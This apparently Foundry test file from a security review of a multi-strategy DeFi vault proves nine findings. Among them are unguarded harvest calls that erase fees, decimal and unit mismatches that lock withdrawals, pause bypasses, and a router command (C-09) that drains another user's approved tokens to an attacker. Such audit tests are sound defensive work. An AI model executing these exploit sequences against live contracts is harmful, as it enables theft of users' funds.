// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

import {Test} from "forge-std/Test.sol";
import {ERC1967Proxy} from "@openzeppelin/contracts/proxy/ERC1967/ERC1967Proxy.sol";
import {ERC20} from "@openzeppelin/contracts/token/ERC20/ERC20.sol";
import {IERC20} from "@openzeppelin/contracts/token/ERC20/IERC20.sol";
import {ERC4626} from "@openzeppelin/contracts/token/ERC20/extensions/ERC4626.sol";
import {IERC20Metadata} from "@openzeppelin/contracts/token/ERC20/extensions/IERC20Metadata.sol";

import {MultiStrategyVault} from "contracts/core/MultiStrategyVault.sol";
import {MultiStrategy} from "contracts/core/MultiStrategy.sol";
import {VaultRouter} from "contracts/core/VaultRouter.sol";
import {Command} from "contracts/core/MultiCommand.sol";
import {Commands} from "contracts/core/router/Commands.sol";
import {IStrategy} from "contracts/interfaces/core/IStrategy.sol";
import {IVault} from "contracts/interfaces/core/IVault.sol";
import {IWETH} from "contracts/interfaces/tokens/IWETH.sol";
import {StrategySupplyAAVEv3} from "contracts/core/strategies/StrategySupplyAAVEv3.sol";
import {StrategySupplyERC4626} from "contracts/core/strategies/StrategySupplyERC4626.sol";
import {AaveV3PoolMock} from "contracts/mocks/AAVE3PoolMock.sol";
import {ERC20Mock} from "contracts/mocks/ERC20Mock.sol";
import {WETH} from "contracts/mocks/WETH.sol";
import {DataTypes} from "contracts/interfaces/aave/v3/DataTypes.sol";

/// Yield-bearing ERC4626 (OZ 4.9 reference implementation): yield is simulated by donating assets.
contract YieldVault4626 is ERC4626 {
    constructor(IERC20 a) ERC20("Yield Vault", "yV") ERC4626(a) {}
}

/// Six-decimals token (USDC-like)
contract Token6 is ERC20 {
    constructor(address to) ERC20("USD Coin", "USDC") {
        _mint(to, 1e30);
    }

    function decimals() public pure override returns (uint8) {
        return 6;
    }
}

/// aToken with the decimals of its underlying (as in real AAVE v3)
contract AToken6 is ERC20 {
    address public pool;

    constructor() ERC20("aUSDC", "aUSDC") {
        pool = msg.sender;
    }

    function decimals() public pure override returns (uint8) {
        return 6;
    }

    function mint(address to, uint256 a) external {
        require(msg.sender == pool);
        _mint(to, a);
    }

    function burn(address from, uint256 a) external {
        require(msg.sender == pool);
        _burn(from, a);
    }
}

/// Minimal AAVE v3 pool stand-in: supply / withdraw / getReserveData, 1:1 aTokens in underlying decimals.
contract MiniAavePool {
    IERC20 public underlying;
    AToken6 public aToken;

    constructor(IERC20 u) {
        underlying = u;
        aToken = new AToken6();
    }

    function supply(address, uint256 amount, address onBehalfOf, uint16) external {
        underlying.transferFrom(msg.sender, address(this), amount);
        aToken.mint(onBehalfOf, amount);
    }

    function withdraw(address, uint256 amount, address to) external returns (uint256) {
        aToken.burn(msg.sender, amount);
        underlying.transfer(to, amount);
        return amount;
    }

    function getReserveData(address) external view returns (DataTypes.ReserveData memory r) {
        r.aTokenAddress = address(aToken);
    }
}

contract ReviewCTest is Test {
    address internal admin = address(0xAD);
    address internal alice = address(0xA11CE);
    address internal bob = address(0xB0B);
    address internal attacker = address(0xBAD);
    address internal treasury = address(0x7EA5);

    ERC20Mock internal token;
    WETH internal weth;

    function setUp() public {
        token = new ERC20Mock("Asset", "AST", 1e30, address(this));
        weth = new WETH();
        token.transfer(alice, 1e24);
        token.transfer(bob, 1e24);
    }

    // ------------------------------------------------------------------ helpers

    function _aaveStrategy(IERC20 asset_) internal returns (StrategySupplyAAVEv3 s, AaveV3PoolMock pool) {
        pool = new AaveV3PoolMock(asset_, asset_);
        s = new StrategySupplyAAVEv3(address(this), address(asset_), address(pool));
    }

    function _vault(
        address asset_,
        IStrategy[] memory strats,
        uint16[] memory w
    ) internal returns (MultiStrategyVault v) {
        MultiStrategyVault impl = new MultiStrategyVault();
        bytes memory init = abi.encodeWithSelector(
            MultiStrategyVault.initialize.selector,
            admin,
            "Vault",
            "V",
            asset_,
            strats,
            w,
            address(weth)
        );
        v = MultiStrategyVault(payable(address(new ERC1967Proxy(address(impl), init))));
        for (uint256 i = 0; i < strats.length; i++) {
            // strategies are Ownable; the vault must be their owner
            (bool ok, ) = address(strats[i]).call(abi.encodeWithSignature("transferOwnership(address)", address(v)));
            require(ok, "own");
        }
    }

    function _deposit(MultiStrategyVault v, address who, uint256 amt) internal returns (uint256 sh) {
        vm.startPrank(who);
        IERC20(v.asset()).approve(address(v), amt);
        sh = v.deposit(amt, who);
        vm.stopPrank();
    }

    function _harvestCmd() internal pure returns (IVault.RebalanceCommand[] memory c) {
        c = new IVault.RebalanceCommand[](1);
        c[0] = IVault.RebalanceCommand({action: 0x01, data: ""});
    }

    function _oneAaveVault() internal returns (MultiStrategyVault v, StrategySupplyAAVEv3 s, AaveV3PoolMock pool) {
        (s, pool) = _aaveStrategy(IERC20(address(token)));
        IStrategy[] memory st = new IStrategy[](1);
        st[0] = IStrategy(address(s));
        uint16[] memory w = new uint16[](1);
        w[0] = 10000;
        v = _vault(address(token), st, w);
        vm.startPrank(admin);
        v.setFeeReceiver(treasury);
        v.setPerformanceFee(100 * 1e6); // 10%
        vm.stopPrank();
    }

    /// interest accrues on AAVE: aToken balance grows and the pool holds the extra underlying
    function _accrue(AaveV3PoolMock pool, address strat, uint256 amt) internal {
        pool.mintAtokensArbitrarily(strat, amt);
        token.transfer(address(pool), amt);
    }

    // ---------------------------------------------------------------- C-01
    /// Control: with no interference, a harvest after yield mints performance-fee shares to the treasury.
    function test_C01_control_feeMintedOnYield() public {
        (MultiStrategyVault v, StrategySupplyAAVEv3 s, AaveV3PoolMock pool) = _oneAaveVault();
        _deposit(v, alice, 100e18);
        _accrue(pool, address(s), 10e18);
        vm.prank(admin);
        v.rebalance(_harvestCmd());
        assertGt(v.balanceOf(treasury), 0, "control: fee shares minted");
    }

    /// Any outsider calls StrategySupplyBase.harvest() (no onlyOwner, unlike deploy/undeploy and
    /// StrategyLeverage.harvest) right before the vault harvest: the yield is absorbed into _deployedAmount
    /// and the vault's performance fee on it is never minted.
    function test_C01_anyoneHarvestsStrategy_feeLost() public {
        (MultiStrategyVault v, StrategySupplyAAVEv3 s, AaveV3PoolMock pool) = _oneAaveVault();
        _deposit(v, alice, 100e18);
        _accrue(pool, address(s), 10e18);

        vm.prank(attacker);
        int256 change = s.harvest(); // outsider call succeeds
        assertEq(change, int256(10e18));

        vm.prank(admin);
        v.rebalance(_harvestCmd());
        assertEq(v.balanceOf(treasury), 0, "performance fee on 10e18 profit lost");
    }

    // ---------------------------------------------------------------- C-02
    /// StrategySupplyBase.undeploy never lowers _deployedAmount. After a user withdrawal the next harvest sees a
    /// phantom loss, so real yield earned afterwards escapes the performance fee.
    function test_C02_undeployKeepsStaleDeployedAmount_yieldUnfeed() public {
        (MultiStrategyVault v, StrategySupplyAAVEv3 s, AaveV3PoolMock pool) = _oneAaveVault();
        _deposit(v, alice, 100e18);
        vm.prank(admin);
        v.setWithdrawalFee(0);

        uint256 half = v.balanceOf(alice) / 2;
        vm.prank(alice);
        v.redeem(half, alice, alice); // 50e18 leaves the strategy

        _accrue(pool, address(s), 10e18); // real profit of 10e18 after the withdrawal

        vm.prank(admin);
        v.rebalance(_harvestCmd());
        // strategy reported -40e18 (60 now vs stale 100), so no fee on the real +10e18
        assertEq(v.balanceOf(treasury), 0, "no performance fee despite 10e18 real yield");
        assertEq(s.totalAssets(), 60e18);
    }

    // ---------------------------------------------------------------- C-03
    /// After the manager adds a strategy (weight 0, no assets yet), every withdrawal and redeem reverts:
    /// _deallocateAssets calls undeploy(0) on the empty strategy and StrategySupplyBase reverts ZeroAmount.
    function test_C03_emptyStrategyBlocksAllWithdrawals() public {
        (MultiStrategyVault v, , ) = _oneAaveVault();
        _deposit(v, alice, 100e18);

        (StrategySupplyAAVEv3 s2, ) = _aaveStrategy(IERC20(address(token)));
        s2.transferOwnership(address(v));
        vm.prank(admin);
        v.addStrategy(IStrategy(address(s2)));

        uint256 sh = v.balanceOf(alice);
        vm.prank(alice);
        vm.expectRevert(bytes4(keccak256("ZeroAmount()")));
        v.redeem(sh, alice, alice);

        vm.prank(alice);
        vm.expectRevert(bytes4(keccak256("ZeroAmount()")));
        v.withdraw(10e18, alice, alice);
    }

    /// Same root cause with no admin action at all: a small strategy share rounds to 0 for small withdrawals.
    function test_C03_smallWithdrawalRevertsOnRounding() public {
        (StrategySupplyAAVEv3 s1, ) = _aaveStrategy(IERC20(address(token)));
        (StrategySupplyAAVEv3 s2, ) = _aaveStrategy(IERC20(address(token)));
        IStrategy[] memory st = new IStrategy[](2);
        st[0] = IStrategy(address(s1));
        st[1] = IStrategy(address(s2));
        uint16[] memory w = new uint16[](2);
        w[0] = 9999;
        w[1] = 1;
        MultiStrategyVault v = _vault(address(token), st, w);
        _deposit(v, alice, 100e18);
        vm.prank(alice);
        vm.expectRevert(bytes4(keccak256("ZeroAmount()")));
        v.withdraw(1000, alice, alice);
    }

    // ---------------------------------------------------------------- C-04
    /// addStrategy never approves the new strategy (initialize does). Once the manager gives it weight,
    /// every deposit reverts and the strategy can never be funded (no function grants the allowance).
    function test_C04_addedStrategyNeverApproved_depositsRevert() public {
        (MultiStrategyVault v, , ) = _oneAaveVault();
        _deposit(v, alice, 100e18);

        (StrategySupplyAAVEv3 s2, ) = _aaveStrategy(IERC20(address(token)));
        s2.transferOwnership(address(v));
        vm.startPrank(admin);
        v.addStrategy(IStrategy(address(s2)));
        uint16[] memory w = new uint16[](2);
        w[0] = 5000;
        w[1] = 5000;
        v.setWeights(w);
        vm.stopPrank();

        assertEq(token.allowance(address(v), address(s2)), 0);
        vm.startPrank(bob);
        token.approve(address(v), 10e18);
        vm.expectRevert(bytes("ERC20: insufficient allowance"));
        v.deposit(10e18, bob);
        vm.stopPrank();
    }

    // ---------------------------------------------------------------- C-05
    /// StrategySupplyERC4626 mixes units: deploy/undeploy return the 4626 *shares* and totalAssets returns the
    /// share balance. Once the underlying 4626 earns yield, a full redeem asks the strategy for `amount`, the
    /// strategy withdraws `amount` assets but forwards only `shares` tokens and reports `amount`: the vault's
    /// transfer fails, so the last holder cannot exit, and the gap is stranded in the strategy.
    function test_C05_erc4626UnitsMismatch_withdrawRevertsAfterYield() public {
        YieldVault4626 yv = new YieldVault4626(IERC20(address(token)));
        StrategySupplyERC4626 s = new StrategySupplyERC4626(address(this), address(token), address(yv));
        IStrategy[] memory st = new IStrategy[](1);
        st[0] = IStrategy(address(s));
        uint16[] memory w = new uint16[](1);
        w[0] = 10000;
        MultiStrategyVault v = _vault(address(token), st, w);
        vm.prank(admin);
        v.setWithdrawalFee(0);

        _deposit(v, alice, 100e18);
        // underlying 4626 earns 10% over time
        token.transfer(address(yv), 10e18);
        assertEq(v.totalAssets(), 100e18, "vault still reports share count, not 110e18 assets");

        uint256 sh = v.balanceOf(alice);
        vm.prank(alice);
        vm.expectRevert(bytes("ERC20: transfer amount exceeds balance"));
        v.redeem(sh, alice, alice);
    }

    /// Same mismatch: a partial withdrawal succeeds but part of the assets is stranded in the strategy.
    /// Same mismatch with two holders: once the 4626 has earned yield even a small partial withdrawal reverts,
    /// and the vault harvest never sees the yield (balance is counted in 4626 shares, which do not grow).
    function test_C05_erc4626UnitsMismatch_partialWithdrawReverts() public {
        YieldVault4626 yv = new YieldVault4626(IERC20(address(token)));
        StrategySupplyERC4626 s = new StrategySupplyERC4626(address(this), address(token), address(yv));
        IStrategy[] memory st = new IStrategy[](1);
        st[0] = IStrategy(address(s));
        uint16[] memory w = new uint16[](1);
        w[0] = 10000;
        MultiStrategyVault v = _vault(address(token), st, w);
        vm.prank(admin);
        v.setWithdrawalFee(0);
        vm.startPrank(admin);
        v.setFeeReceiver(treasury);
        v.setPerformanceFee(100 * 1e6);
        vm.stopPrank();
        _deposit(v, alice, 100e18);
        _deposit(v, bob, 100e18);
        token.transfer(address(yv), 20e18); // underlying earns +10%

        vm.prank(admin);
        v.rebalance(_harvestCmd());
        assertEq(v.balanceOf(treasury), 0, "yield invisible to harvest");

        vm.prank(alice);
        vm.expectRevert(bytes("ERC20: transfer amount exceeds balance"));
        v.withdraw(1e18, alice, alice);
    }

    // ---------------------------------------------------------------- C-06
    /// StrategySupplyAAVEv3._getBalance scales aToken balance to 18 decimals while deploy amounts stay in the
    /// asset's decimals. For a 6-decimals asset the first harvest reports a profit of ~1e12x the deposit and the
    /// treasury is minted almost the whole vault.
    function test_C06_aaveDecimals_harvestMintsHugeFee() public {
        Token6 usdc = new Token6(address(this));
        usdc.transfer(alice, 1_000e6);
        MiniAavePool pool = new MiniAavePool(IERC20(address(usdc)));
        StrategySupplyAAVEv3 s = new StrategySupplyAAVEv3(address(this), address(usdc), address(pool));
        IStrategy[] memory st = new IStrategy[](1);
        st[0] = IStrategy(address(s));
        uint16[] memory w = new uint16[](1);
        w[0] = 10000;
        MultiStrategyVault v = _vault(address(usdc), st, w);
        vm.startPrank(admin);
        v.setFeeReceiver(treasury);
        v.setPerformanceFee(100 * 1e6); // 10%
        vm.stopPrank();

        _deposit(v, alice, 1_000e6);
        assertEq(v.totalAssets(), 1_000e18, "totalAssets in 18 decimals for a 6-decimals asset");

        vm.prank(admin);
        v.rebalance(_harvestCmd());
        // no real yield at all, yet the treasury now owns >= 9% of supply
        assertGt(v.balanceOf(treasury) * 100, v.totalSupply() * 9);

        // and the depositor cannot withdraw: undeploy asks for 1e12x the real balance
        uint256 sh = v.balanceOf(alice);
        vm.prank(alice);
        vm.expectRevert();
        v.redeem(sh, alice, alice);
    }

    // ---------------------------------------------------------------- C-07
    /// Pause docs: "When the contract is paused, deposit, withdraw, and rebalance cannot be called without reverting."
    /// rebalance has no whenNotPaused: harvest/fee mint, strategy moves and weight changes still run while paused.
    function test_C07_rebalanceRunsWhilePaused() public {
        (MultiStrategyVault v, StrategySupplyAAVEv3 s, AaveV3PoolMock pool) = _oneAaveVault();
        _deposit(v, alice, 100e18);
        _accrue(pool, address(s), 10e18);
        vm.startPrank(admin);
        v.pause();
        assertTrue(v.paused());
        bool ok = v.rebalance(_harvestCmd());
        vm.stopPrank();
        assertTrue(ok);
        assertGt(v.balanceOf(treasury), 0, "fees minted while paused");
    }

    // ---------------------------------------------------------------- C-08
    /// ERC4626 (declared in scope): maxDeposit/maxMint MUST return 0 when deposits are disabled, and
    /// maxWithdraw/maxRedeem must not exceed what withdraw/redeem accept. While paused they still advertise limits
    /// and the matching calls revert.
    function test_C08_maxFunctionsIgnorePause() public {
        (MultiStrategyVault v, , ) = _oneAaveVault();
        _deposit(v, alice, 100e18);
        vm.prank(admin);
        v.pause();
        assertEq(v.maxDeposit(bob), type(uint256).max);
        assertEq(v.maxMint(bob), type(uint256).max);
        assertGt(v.maxRedeem(alice), 0);
        assertGt(v.maxWithdraw(alice), 0);

        vm.startPrank(bob);
        token.approve(address(v), 1e18);
        vm.expectRevert(bytes("Pausable: paused"));
        v.deposit(1e18, bob);
        vm.stopPrank();
        uint256 sh = v.balanceOf(alice);
        vm.prank(alice);
        vm.expectRevert(bytes("Pausable: paused"));
        v.redeem(sh, alice, alice);
    }

    // ---------------------------------------------------------------- C-09
    /// VaultRouter PUSH_TOKEN_FROM / PULL_TOKEN_FROM take an arbitrary `from`: anyone moves tokens of any user
    /// who approved the router (users must approve it to use it).
    function test_C09_routerPushTokenFromStealsApprovals() public {
        VaultRouter impl = new VaultRouter();
        VaultRouter router = VaultRouter(
            payable(
                address(
                    new ERC1967Proxy(
                        address(impl),
                        abi.encodeWithSelector(VaultRouter.initialize.selector, admin, IWETH(address(weth)))
                    )
                )
            )
        );
        vm.prank(alice);
        token.approve(address(router), type(uint256).max); // standing approval for later router use

        Command[] memory cmds = new Command[](1);
        cmds[0] = Command({
            action: uint256(Commands.PUSH_TOKEN_FROM),
            data: abi.encode(address(token), alice, attacker, 1e24)
        });
        vm.prank(attacker);
        router.execute(cmds);
        assertEq(token.balanceOf(attacker), 1e24);
        assertEq(token.balanceOf(alice), 0);
    }
}
